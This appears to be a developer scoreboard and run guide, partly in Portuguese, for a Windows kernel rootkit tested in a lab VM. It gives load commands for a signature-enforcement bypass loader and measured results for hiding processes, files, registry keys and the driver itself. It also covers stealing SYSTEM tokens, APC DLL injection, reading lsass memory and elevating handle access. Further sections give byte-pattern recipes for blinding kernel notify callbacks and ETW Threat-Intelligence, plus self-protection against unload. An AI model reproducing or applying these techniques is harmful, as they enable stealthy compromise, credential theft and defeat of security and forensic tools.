# Self scoreboard

Four user-mode probes that check the driver from the outside, the same way an
ARK would.

> **Evidence level.** Every row in this file comes from tools that live in this
> repository (`kmprobe`, `devlist`, `t_drvobj`, `wcchan`), run inside the author's
> VM. They call the same user-mode APIs an ARK or a forensic collector uses
> (`CreateToolhelp32Snapshot`, `NtQuerySystemInformation`, `NtQueryDirectoryObject`,
> `OpenProcess`, `RegOpenKeyEx`, `DeviceIoControl`), but they are still project code
> and share its assumptions: the rows below are *reproducible claims with their
> transcript*, not independent confirmation. `docs/VERIFICATION.md` lists the same
> claims with the third-party check (WinDbg, MemProcFS, Process Explorer, WPA, ...)
> to run against them, marked "not run" until someone records it.

## Probes

| probe | what it asks |
|---|---|
| `kmprobe.exe` | device `\\.\WincacheKm` + IOCTL: (incl. `IOCTL_KM_PPL` `--ppl <pid>`, `IOCTL_KM_AUX` = AuxKlib module list) `HP_*` rows via `--hprobe <pid>`;  `KM_STATUS`, `KM_CNT`, `KM_POL`, `KM_OB`, `KM_OBC`, `KM_CIDF`, `KM_COMM`, `KM_WFP`; process visibility via `CreateToolhelp32Snapshot` and `SystemProcessInformation`; `\Driver` module list name check; service key visibility (`REG_SVC_KEY_VISIBLE`); registry value hiding; file/directory hiding; CID diagnostic rows |
| `t_drvobj.exe` | raw kernel object view: `\Driver` directory (via `\GLOBAL??`/object manager), `SystemModuleInformation` count + hits, `sc` service existence for `wincache_km` / `wcboot` |
| `devlist.exe` | enumerates `\Device` and `\GLOBAL??` (`NtOpenDirectoryObject` / `NtQueryDirectoryObject`), `devlist try` opens the known candidate device names |
| `wcchan.exe` | the dxgkrnl-vtable syscall channel (`CommPid`/`CommHandle`) |

## Last snapshot - UMBRA-LAB, build 26300, `DseLoader --svc wcboot` (testsigning off)

```
PROC_DUMMY_VISIBLE=0
NT_PROC_DUMMY_VISIBLE=0
DRV_MODULE_VISIBLE=0
REG_SVC_KEY_VISIBLE=0
REGVAL_KEY_OPEN_FAIL=2
FILE_LIST=.,..,hidden.bin
FILE_DIR_ENTRY_VISIBLE=1
FILE_OPEN_OK=1 err=0
FILE_DIR_IN_PROGRAMDATA=1
KM_STATUS enabled=1 deny=1 linksOff=0x1D8 hidden=1 polLoaded=1 filter=0 regcb=1 objcb=1
KM_CNT enumKey=7737 enumVal=13463 queryVal=96779 lastErr=0x0 reloads=1
KM_POL img=1[wincache_*] path=1[C:\ProgramData\WinCache] regKey=1 regVal=1
KM_OB status=0x0 hiddenPid=376 hiddenPid2=0
KM_TR wanted=0 found=0x0 bypass=1124 inReg=0 n=0
KM_OBC calls=43654 matched=6 stage=2 lastPid=376
KM_CIDF found=1 thHid=1
KM_COMM hooked=0 calls=0
KM_WFP on=0 filters=0 err=0x0 apps=0
CID found=1 level=1 okSys=1 myPid=4400 myEntryOk=1 thHid=1 saveN=2 err=0
CID_ADDR table=0xFFFFC58084232E00 ...
CID_SCAN tries=1 cand=15644 entry=5739 dec=5739 noHead=0 ...
CID_DIAG mods=1 lv0=9246 lv1=3480 lv2=1037 base=0xFFFFF802C1A00000 ...
CID_DECOY 0xFFFF808F0727B0E0

DRV_OBJ open=0x00000000 total=104 hits=0
MODS total=169 hits=0
SVC wincache_km exists=0 err=1060
SVC wcboot exists=1 err=0        (before `sc delete wcboot`)

\Device   : WincacheKm  [Device]   (total=165)
\GLOBAL?? : WincacheKm  [SymbolicLink] (total=136)
```

## Reading

Passing: hidden process invisible to both user-mode enumerations, driver absent
from `\Driver` and from `SystemModuleInformation`, service key absent, registry
value hiding works (query fails), `hiddenPid=376` bound by the object callback
(`matched=6`), CID slot swapped (`found=1 thHid=1 myEntryOk=1`).

Holes the scoreboard showed, and their status:

1. **CLOSED - device + symlink were visible** (`\Device\WincacheKm`,
   `\GLOBAL??\WincacheKm`) and `\\.\WincacheKm` opened from user mode.
   Fix: the named control device now exists only while the policy value
   `DevOn=1`; default (value absent, and always in the wcboot path where there
   is no `Parameters` key) is **no device and no symlink** - `devlist` shows
   nothing and `devlist try` gets `err=2` on both spellings. `IoCreateDevice` /
   `IoDeleteSymbolicLink`+`IoDeleteDevice` run from the worker on the 250 ms
   policy tick, so the switch is live in both directions with no reload.
   The IOCTL rows of the snapshot above (KM_STATUS / CID_*) were taken with
   `DevOn=1` on purpose - that is the debug/scoreboard switch. Device access is
   further restricted since: `IoCreateDeviceSecure` with the SDDL
   `D:P(A;;GA;;;SY)(A;;GA;;;BA)` + `FILE_DEVICE_SECURE_OPEN`, all IOCTLs moved off
   `FILE_ANY_ACCESS` to `FILE_WRITE_DATA` (codes `0x22A004..0x22A024`, `kmprobe`
   updated) and a dispatcher check that only LocalSystem / Administrators pass -
   see `docs/DEVICE_SECURITY.md`. Verified on 26300.10251 (2026-12-24, rebuilt
   driver + kmprobe): elevated `kmprobe` answers `KM_STATUS ... dev=1`,
   `devlist try` `OK err=0`; standard user gets `IOCTL_OPEN_FAIL=5` and
   `devlist try FAIL err=5`; `DevOn=0` back to `err=2`.

   | `DevOn` | `\Device` | `\GLOBAL??` | `\\.\WincacheKm` | kmprobe |
   |---|---|---|---|---|
   | absent / 0 | absent | absent | `FAIL err=2` | `IOCTL_OPEN_FAIL=2`, hiding rows unchanged (`PROC_DUMMY_VISIBLE=0`, `FILE_OPEN_OK=0 err=2`) |
   | 1 | `WincacheKm [Device]` | `WincacheKm [SymbolicLink]` | `OK err=0` | `KM_STATUS ... filter=1 regcb=1 objcb=1 dev=1` |

   Side effect fixed on the way: the built-in default path literal was
   `L"C:\ProgramData\WinCache"` written with single backslashes (C4129), so
   with `DevOn` the default-policy `KM_POL path` read
   `C:ProgramDataWinCache`. Now `C:\ProgramData\WinCache` (escaped) and the
   `path=1[...]` row is correct without an explicit `HidePaths` value.
2. **Open - file/directory hiding does not apply in the wcboot path**:
   `filter=0` (`FltRegisterFilter` returns `0xC0000034` without a service key),
   so `FILE_DIR_ENTRY_VISIBLE=1` and the hidden file still appears.
3. `KM_WFP`/`KM_COMM` are 0 in this snapshot because no `Parameters` key exists
   in the wcboot path (both are read from policy; toggle them via a key if needed).

## Blocking lists (BlockProcs / BlockImages)

| test | with entry | without entry |
|---|---|---|
| `ping -n 1 127.0.0.1` (cmd) with `BlockProcs=ping.exe` | `Acesso negado.` (CreateProcess ACCESS_DENIED), `blkP=1` | replies normally |
| `sc start wcboot` with `BlockImages=wcboot.sys` | Win32 error **5** (entry point returns ACCESS_DENIED), `sc query` STOPPED, `blkI=1` | (not run: second instance crashes the loader, 0x1A/0x1016) |

Process-creation denial lives in the existing process-notify callback; the
load-image hook is `PsSetLoadImageNotifyRoutine` (pid 0 only) patching the entry
point through an MDL write. Both are policy-driven and active only with `State=1`.

## Process protection (ProtectImages / ProtectLevel+ProtectSig+ProtectSec)

| test (ppltest.exe = copy of PING.EXE, level 0x61/62/12) | State=0 | State=1 | State=0 again |
|---|---|---|---|
| `kmprobe --ppl <pid>` | prot=0x00 sig=2 sec=2 | **prot=0x61 sig=62 sec=12** (`ppl=1`) | prot=0x00 sig=2 sec=2 (`ppl=0`) |
| `OpenProcess(PROCESS_TERMINATE)` | OK | **err=5 ACCESS_DENIED** | OK, terminate works |

Offsets (26100+): sig 0x5F8, sec 0x5F9, protection 0x5FA. Real triples read from the
guest: csrss/services/smss 0x61/62/12, lsass 0x41/60/8, MsMpEng 0x31/55/7.
Caveat: a PPL'd store-app (Notepad) dies; plain Win32 image stays alive.

## AuxKlib and handle probe (item 3 - detection vectors)

| probe | reading |
|---|---|
| `kmprobe` AUX row (`IOCTL_KM_AUX` 0x807; kernel side `AuxKlibInitialize` + `AuxKlibQueryModuleInformation`) | `AUX count=169 found=0 status=0x0 name=-` at State=0 and State=1 - the list enumerates (169 modules) and our module is not in it. No "visible" A/B exists on this build: the driver unlinks from `PsLoadedModuleList` in `DriverEntry` (`KmHideSelfModule`), so AuxKlib never lists it either (it walks the same list). |
| `kmprobe --hprobe 1284` (dummy hidden, `hiddenPid=1284`) | `HP_QUERY_LIMITED=0 err=87`, `HP_QUERY_VMREAD=0 err=87`, `HP_ALL=0 err=87` (ERROR_INVALID_PARAMETER = "no such pid"), `HP_PIDINFO st=0xC000000B` (STATUS_INVALID_PARAMETER from SystemProcessIdInformation class 88) |
| control `--hprobe 844` (visible svchost) | `HP_QUERY_LIMITED=1 err=0`, `HP_IMG_NAME st=0x0 path=\Device\HarddiskVolume4\Windows\System32\svchost.exe`, `HP_QUERY_VMREAD=0 err=5`, `HP_ALL=0 err=5` (no debug privilege), `HP_PIDINFO st=0x0 path=\Device\HarddiskVolume4\Windows\System32\svchost.exe` |

The handle probe is the ring-3 ARK move against a hidden pid: three `OpenProcess` access
levels plus the pid-only `SystemProcessIdInformation` (class 88, no handle needed), which
goes through `PsLookupProcessByProcessId` (the CID table we decoy). All fail with the
"pid does not exist" codes; the control pid answers normally, so the probe itself works.

## Token steal (StealImages / StealPid)

| step | `kmprobe --tok <pid>` | KM_STATUS |
|---|---|---|
| baseline ppltest 9880, State=0 | pid=9880 sid=S-1-5-21-...-1000 | tok=0 |
| `StealImages=ppltest.exe`, State=1 | TOK_TOKEN_FAIL=5 (SYSTEM-owned token: not openable by the lab user), process alive | tok=1 (tokOff=0x248) |
| State=0 | sid=S-1-5-21-...-1000 (restored) | tok=0 |
| syscmd.exe (copy of cmd.exe) + `whoami` child | `nt authority\system` in who.txt | tok=1 within 600 ms, 8/8 samples |

Token offset 0x248 on 26100+ (0x4B8 on 19041..22631). Reference bookkeeping:
PsReferencePrimaryToken(System) transferred to the target field; the old raw field value
saved and written back on restore + PsDereferencePrimaryToken(new); exit-notify drops
the record without a deref (the kernel releases the field's reference).

## APC inject (InjectDll + InjectTid / InjectImages)

| step | reading |
|---|---|
| `InjectTid` = tid 5896 of ppltest 4660 | `inj.txt`: `INJ pid=4660 module=C:\UmbraLab\km\ppltest.exe dll=00007FFD370B0000` |
| `InjectImages=ppltest.exe` (pid 1244) | `inj.txt`: `INJ pid=1244 module=C:\UmbraLab\km\ppltest.exe dll=00007FF842000000`; `inj=1 kern=1 ldr=1` |
| 5 s later | `inj=1 kern=1` (one-shot per pid) |

`LdrLoadDll` from \KnownDlls\ntdll.dll export table (TransferAddress = user base);
`KeInitializeApc`/`KeInsertQueueApc` (UserMode) with `SystemArgument2` = packed
`UNICODE_STRING` in target memory; `KmApcFree` frees the KAPC and bumps `kern`.
Thread ids from `SystemProcessInformation`: Threads[0] at 0x100, stride 0x50, tid at
+0x30 (x64).

## Kernel memory read + handle elevation

| step | reading |
|---|---|
| `kmprobe --read <lsass pid> 0 16` | `base=0x7FF604A80000 st=0x0 got=16 READ_ASC="MZ.............."` (PPL process read from kernel, no handle) |
| `kmprobe --elev <lsass pid>` | `PRE_RPM=0 err=5` -> `eleOld=0x1000 eleNew=0x1FFFFFFF` -> `ELEV_POST_RPM=1 sz=2 MZ` |

`IOCTL_KM_READ` 0x808 (`KM_READ_REQ`/`KM_READ_IO`), policy `ElevatePid` +
`ElevateHandle` + `ElevateMask` (ObjectTable 0x300 on 26100+, TableCode +0x8,
GrantedAccess at entry+8).

## Handle from kernel + full token privileges

| step | reading |
|---|---|
| `kmprobe --hget <lsass pid>` | `st=0x0 access=0x1FFFFF handle=0xD0`, `name=...\lsass.exe`, `HGET_RPM=1 err=0 MZ` |
| `kmprobe --priv <pid> 7` | `TOK pid=... sid=S-1-5-18`, `PRIV_COUNT total=35 enabled=35`, `priv=1 privErr=0x0` |
| child `whoami` / `whoami /priv` | `nt authority\system`; 35/35 privileges Enabled |

`IOCTL_KM_HANDLE` 0x809 (PsLookupProcessByProcessId + ObOpenObjectByPointer,
AccessMode=KernelMode, no OBJ_KERNEL_HANDLE -> handle usable from user mode);
`PrivPid`/`PrivBits` (Token 0x40 privileges, 0x7C/0x98/0xD0 groups + IL, user SID
rewritten to S-1-5-18).

Channel transport (same code paths, `DevOn` absent): `wcchan serve -read <pid>
[addr] [size]` (cmd 2) -> `READ pid=892 base=0x7FF675FC0000 st2=0x0 got=16`,
`CHAN_ASC="MZ.............."`; `wcchan serve -hget <pid>` (cmd 3) -> `st=0x0
access=0x1FFFFF handle=0x164 res=0x205`, `CHAN_RPM=1 err=0 MZ`; same boot
`kmprobe --read` -> `IOCTL_OPEN_FAIL=2` (no device). 5/5 back-to-back `-hget`
after the re-hook fix (`commCalls` +5 each).

## Run

Service path (needed for IOCTL rows - set `DevOn=1` while probing, back to 0):

```
poc_setup.ps1                        # service, Instances\WRCK Instance (alt 370080), Parameters, State=0
DseLoader.exe --svc wincache_km      # State must be 0 here: the reg callback blocks the Instances key read
reg add ...\Parameters /v State    /t REG_DWORD /d 1 /f
reg add ...\Parameters /v DevOn    /t REG_DWORD /d 1 /f   # 1 = expose \\.\WincacheKm for the probe
kmprobe.exe ; devlist.exe ; devlist.exe try ; t_drvobj.exe
reg add ...\Parameters /v DevOn    /t REG_DWORD /d 0 /f   # device + symlink removed in <=250 ms
```

wcboot path (stealth: no service key, no Parameters -> `DevOn` false, no device):

```
sc create wcboot type= kernel binPath= \??\C:\UmbraLab\km\wcboot.sys start= demand
DseLoader.exe --svc wcboot           # loads wincache_km.sys; sc start returns 31 by design
startdum.cmd                         # wincache_dummy.exe
kmprobe.exe  ;  t_drvobj.exe  ;  devlist.exe
sc delete wcboot
```

Never load the service instance while a wcboot instance is still loaded: the
second `MmLoadSystemImageEx` bugchecks `0x1A/0x1016`
(`MiUpdateDriverLoadInProgress`). Reboot between the two paths.

## Blindagem e auto-proteção (medido na VM, build 26300.10251)

```
BlindOn=1     kmprobe: blind=1 bmask=0x0 berr=0        # mascara zerada, sem offset fixo
              BlockProcs=wincache_dummy.exe -> dummy INICIA (callback nao chamado)
BlindOn=0     start do dummy negado (access denied)    # A/B ao vivo, sem reload
SelfProtect=1 sc stop wincache_km -> 1052              # DriverUnload anulado
              reg delete ...\Services\wincache_km -> acesso negado (sdeny=2)
State=0       sc stop -> 0 (unload de volta), sc delete -> EXITO
```

Com `BlindOn=1` + `SelfProtect=1` + unlink do modulo (DkomOn) rodando 120 s: nenhum
evento de bugcheck no log de Sistema (IDs 41/1001) depois do boot.

Onde achar a mascara: nao existe export para `PspNotifyEnableMask`. O driver le o
`BaseDllName` de `ntoskrnl.exe` na lista de modulos, resolve a export table e, nos
proximos 0x250 bytes de cada export `PsSet*NotifyRoutine`, procura
`8B 05 <disp32> A8 <imm8>` (`mov eax,[rip+X]; test al,imm`). O alvo com valor <= 0xFF
e a mascara. Endereco medido: host 26300 -> 0x140d2e6a0; VM 26300.10251 -> 0x140fdaa88
(diferente entre patch levels, por isso a varredura e nao a tabela).

## ETW-TI (medido na VM, build 26300.10251)

```
EtwTiOn=1   etw=1 etwErr=0 etwEn=1 etwVar=0xFFFFF807782FFD78
            etwEntry=0xFFFFAA8933EFFE70 etwGuid=0xFFFFAA893375EBB0 etwHandle=0x0
EtwTiOn=0   etw=0 etwHandle=0xFFFFAA8933EFFE70   (mesmo ETW_REG_ENTRY de volta)
```

Como acha sem simbolo: `EtwThreatIntProvRegHandle` fica em `.data` do ntoskrnl e aponta
para um `ETW_REG_ENTRY`; o `GuidEntry` (`+0x20`) e um `ETW_GUID_ENTRY` com o GUID
`F4E1897C-BB5D-5668-F1D8-040F4D8DD344` nos primeiros bytes. O driver percorre as
secoes nao-executaveis de 8 em 8, valida cada ponteiro com `MmIsAddressValid` e procura
o GUID em `guidEntry[0..0x100]`. `etwEn` le `ProviderEnableInfo.IsEnabled` (`+0x60`).
O codigo que registra o provedor mora na `INIT`, que e descartada depois do boot, por
isso a varredura e pela `.data` e nao pelos xrefs de codigo.

Licao: `__try/__except` em volta de um `memcpy` de ponteiro invalido deu bugcheck 0x50
(nao foi capturado); trocar por `MmIsAddressValid` + leitura de qword resolveu.
